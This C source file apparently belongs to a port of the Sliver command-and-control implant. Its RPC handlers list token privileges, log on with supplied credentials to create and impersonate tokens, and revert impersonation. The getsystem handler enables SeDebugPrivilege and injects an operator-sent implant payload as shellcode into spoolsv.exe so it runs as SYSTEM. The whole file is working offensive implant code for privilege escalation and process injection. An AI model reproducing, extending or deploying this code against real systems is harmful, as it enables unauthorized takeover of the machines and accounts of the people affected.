/* src/rpc/handlers/token.c - token domain (v0.28 W1).
 *
 * Moved verbatim out of dispatch.c; entry points lose `static` so the routing table can reach
 * them, and the helpers they use travel with them. Nothing here was rewritten - if a line looks
 * odd it was odd before the move.
 */
#include "handlers.h"

#include "sliver/runtime.h"
#include "sliver/fs.h"
#include "sliver/log.h"
#include "sliver/platform.h"
#include "sliver/privs.h"
#include "sliver/services.h"
#include "sliver/token.h"
#include "sliver/runas.h"
#include "sliver/inject.h"
#include "sliver/proc.h"
#include "sliver/registry.h"
#include "sliver/screenshot.h"
#include "sliver/dllload.h"
#include "sliver/crypto.h"
#include "sliver/ext.h"
#include "sliver/extfiles.h"

#include <errno.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

/* Per-OS standard headers, in one place (v0.28 W1). */
#include "sliver/os.h"

int handle_getprivs(const sliver_envelope_t *req, sliver_buf_t *out) {
  char integrity[32];
  char proc_name[256];
  sliver_priv_t *privs;
  int n;
  int rc;

  (void)req;
  integrity[0] = 0;
  proc_name[0] = 0;
  /* Heap, not a 25 KiB stack array: the RPC runs on the session read loop, and a token with many
   * privileges (an elevated one) was enough to make the frame questionable. */
  privs = (sliver_priv_t *)calloc(96, sizeof(sliver_priv_t));
  if (privs == NULL) {
    return sliver_getprivs_encode(out, NULL, 0, NULL, NULL, "getprivs: out of memory");
  }
  LOG_DEBUG("rpc: getprivs enter");
  n = sliver_getprivs(privs, 96, integrity, sizeof(integrity), proc_name, sizeof(proc_name));
  LOG_DEBUG("rpc: getprivs -> %d privileges (%s)", n, integrity);
  if (n < 0) {
    free(privs);
    return sliver_getprivs_encode(out, NULL, 0, NULL, NULL, "getprivs: token query failed");
  }
  rc = sliver_getprivs_encode(out, privs, n, integrity, proc_name, NULL);
  free(privs);
  return rc;
}

int handle_rev2self(const sliver_envelope_t *req, sliver_buf_t *out) {
  (void)req;
  if (sliver_revert_to_self() != 0) {
    char err[128];
    /* Tag the reason: without the code the operator cannot tell a missing privilege from a
     * broken impersonation state. The Go implant prints RevertToSelf's error verbatim. */
    (void)snprintf(err, sizeof(err), "rev2self: RevertToSelf failed (%s %lu)",
                   sliver_fs_error_tag(), sliver_token_last_error());
    return sliver_empty_response_encode(out, err);
  }
  return sliver_empty_response_encode(out, NULL);
}

static int sliver_maketoken_decode(const void *data, size_t len, char *user, size_t ucap,
                                   char *pass, size_t pcap, char *domain, size_t dcap,
                                   uint32_t *logon_type) {
  sliver_reader_t r;
  uint32_t field, wire;
  int rc;

  user[0] = 0;
  pass[0] = 0;
  domain[0] = 0;
  *logon_type = 0;
  sliver_reader_init(&r, data, len);
  while ((rc = sliver_reader_next(&r, &field, &wire)) == 0) {
    if (wire == 2 && field == 1) {
      if (sliver_reader_string(&r, user, ucap) != 0) return -1;
    } else if (wire == 2 && field == 2) {
      if (sliver_reader_string(&r, pass, pcap) != 0) return -1;
    } else if (wire == 2 && field == 3) {
      if (sliver_reader_string(&r, domain, dcap) != 0) return -1;
    } else if (wire == 0 && field == 4) {
      uint64_t v;
      if (sliver_reader_varint(&r, &v) != 0) return -1;
      *logon_type = (uint32_t)v;
    } else if (sliver_reader_skip(&r, wire) != 0) {
      return -1;
    }
  }
  return rc == 1 ? 0 : -1;
}

int handle_make_token(const sliver_envelope_t *req, sliver_buf_t *out) {
  char user[256];
  char pass[256];
  char domain[256];
  uint32_t logon_type = 0;

  if (sliver_maketoken_decode(req->data, req->data_len, user, sizeof(user), pass, sizeof(pass),
                              domain, sizeof(domain), &logon_type) != 0) {
    return -1;
  }
  if (sliver_make_token(user, pass, domain, logon_type) != 0) {
    char err[160];
    unsigned long code = sliver_token_last_error();
    (void)snprintf(err, sizeof(err),
                   "make-token: LogonUser failed (Win32 %lu%s)", code,
                   code == 1326 ? " = bad user name or password"
                                : (code == 1385 ? " = logon type not granted" : ""));
    return sliver_empty_response_encode(out, err);
  }
  LOG_DEBUG("rpc: make-token %s\\%s ok", domain, user);
  return sliver_empty_response_encode(out, NULL);
}

/* InvokeGetSystemReq{Data=1 bytes, HostingProcess=2 string, Request=9}. */
static int getsystem_decode(const void *data, size_t len, const uint8_t **payload,
                           size_t *payload_len, char *hosting, size_t hosting_cap) {
  sliver_reader_t r;
  uint32_t field, wire;
  int rc;

  *payload = NULL;
  *payload_len = 0;
  hosting[0] = 0;
  sliver_reader_init(&r, data, len);
  while ((rc = sliver_reader_next(&r, &field, &wire)) == 0) {
    if (field == 1 && wire == 2) {
      if (sliver_reader_bytes(&r, payload, payload_len) != 0) {
        return -1;
      }
    } else if (field == 2 && wire == 2) {
      if (sliver_reader_string(&r, hosting, hosting_cap) != 0) {
        return -1;
      }
    } else if (sliver_reader_skip(&r, wire) != 0) {
      return -1;
    }
  }
  return 0;
}

static uint32_t getsystem_find_pid(const char *exe) {
  sliver_proc_t *procs = NULL;
  size_t count = 0;
  size_t i;
  uint32_t pid = 0;

  if (sliver_proc_list(0, &procs, &count) != 0) {
    return 0;
  }
  for (i = 0; i < count; ++i) {
    const char *name = procs[i].exe;
    const char *base = name;
    const char *p;
    for (p = name; *p != 0; ++p) {
      if (*p == '\\' || *p == '/') {
        base = p + 1;
      }
    }
    if (sliver_exe_name_equal(base, exe) != 0) {
      pid = (uint32_t)procs[i].pid;
      break;
    }
  }
  sliver_proc_free(procs);
  return pid;
}

int handle_getsystem(const sliver_envelope_t *req, sliver_buf_t *out) {
  const uint8_t *payload = NULL;
  size_t payload_len = 0;
  char hosting[128];
  char err[384];
  uint32_t pid;

  if (getsystem_decode(req->data, req->data_len, &payload, &payload_len, hosting, sizeof(hosting)) !=
      0) {
    return sliver_empty_response_encode(out, "getsystem: malformed request");
  }
  if (payload == NULL || payload_len == 0) {
    /* The console builds a fresh implant from the session config and sends it as the payload;
     * without it there is nothing to run as SYSTEM. */
    return sliver_empty_response_encode(out, "getsystem: no payload from the console");
  }
  if (hosting[0] == 0) {
    (void)snprintf(hosting, sizeof(hosting), "spoolsv.exe");
  }
  if (sliver_priv_enable("SeDebugPrivilege") != 0) {
    (void)snprintf(err, sizeof(err),
                   "getsystem: SeDebugPrivilege unavailable (win32 %lu); this token does not hold "
                   "it (filtered administrator token) - start the implant elevated",
                   sliver_token_last_error());
    return sliver_empty_response_encode(out, err);
  }
  pid = getsystem_find_pid(hosting);
  if (pid == 0) {
    /* The Go implant silently returns success when nothing matches, which looks like a broken
     * button; say it instead. */
    (void)snprintf(err, sizeof(err), "getsystem: hosting process '%s' not found", hosting);
    return sliver_empty_response_encode(out, err);
  }
  if (sliver_inject_shellcode(pid, payload, payload_len, 0) != 0) {
    (void)snprintf(err, sizeof(err), "getsystem: %s into %s (pid %lu) failed (win32 %lu)",
                   sliver_inject_last_step(), hosting, (unsigned long)pid,
                   sliver_inject_last_error());
    return sliver_empty_response_encode(out, err);
  }
  LOG_DEBUG("getsystem: payload injected into %s (pid %lu)", hosting, (unsigned long)pid);
  return sliver_empty_response_encode(out, NULL);
}

/* ImpersonateReq { string Username = 1; } -> re-activate the token make-token cached. */
static int sliver_impersonate_decode(const void *data, size_t len, char *user, size_t cap) {
  sliver_reader_t r;
  uint32_t field, wire;
  int rc;

  user[0] = 0;
  sliver_reader_init(&r, data, len);
  while ((rc = sliver_reader_next(&r, &field, &wire)) == 0) {
    if (field == 1 && wire == 2) {
      size_t n = 0;
      const uint8_t *bytes = NULL;
      if (sliver_reader_bytes(&r, &bytes, &n) != 0) {
        return -1;
      }
      if (n >= cap) {
        n = cap - 1;
      }
      memcpy(user, bytes, n);
      user[n] = 0;
      continue;
    }
    if (sliver_reader_skip(&r, wire) != 0) {
      return -1;
    }
  }
  return rc == 1 && user[0] != 0 ? 0 : -1;
}

int handle_impersonate(const sliver_envelope_t *req, sliver_buf_t *out) {
  char user[256];
  if (sliver_impersonate_decode(req->data, req->data_len, user, sizeof(user)) != 0) {
    return sliver_empty_response_encode(out, "impersonate: missing username");
  }
  if (sliver_impersonate_cached(user) != 0) {
    unsigned long code = sliver_token_last_error();
    char err[192];
    /* The trailing %s is always empty (kept for the historical message shape), and the user name
     * is bounded so the format cannot truncate - the POSIX build compiles this file with -Werror
     * and format-truncation is a real finding, not noise. */
    (void)snprintf(err, sizeof(err),
                   "impersonate: no cached token for '%.120s' (run make-token first)", user);
    (void)code;
    return sliver_empty_response_encode(out, err);
  }
  LOG_DEBUG("rpc: impersonate %s ok", user);
  return sliver_empty_response_encode(out, NULL);
}
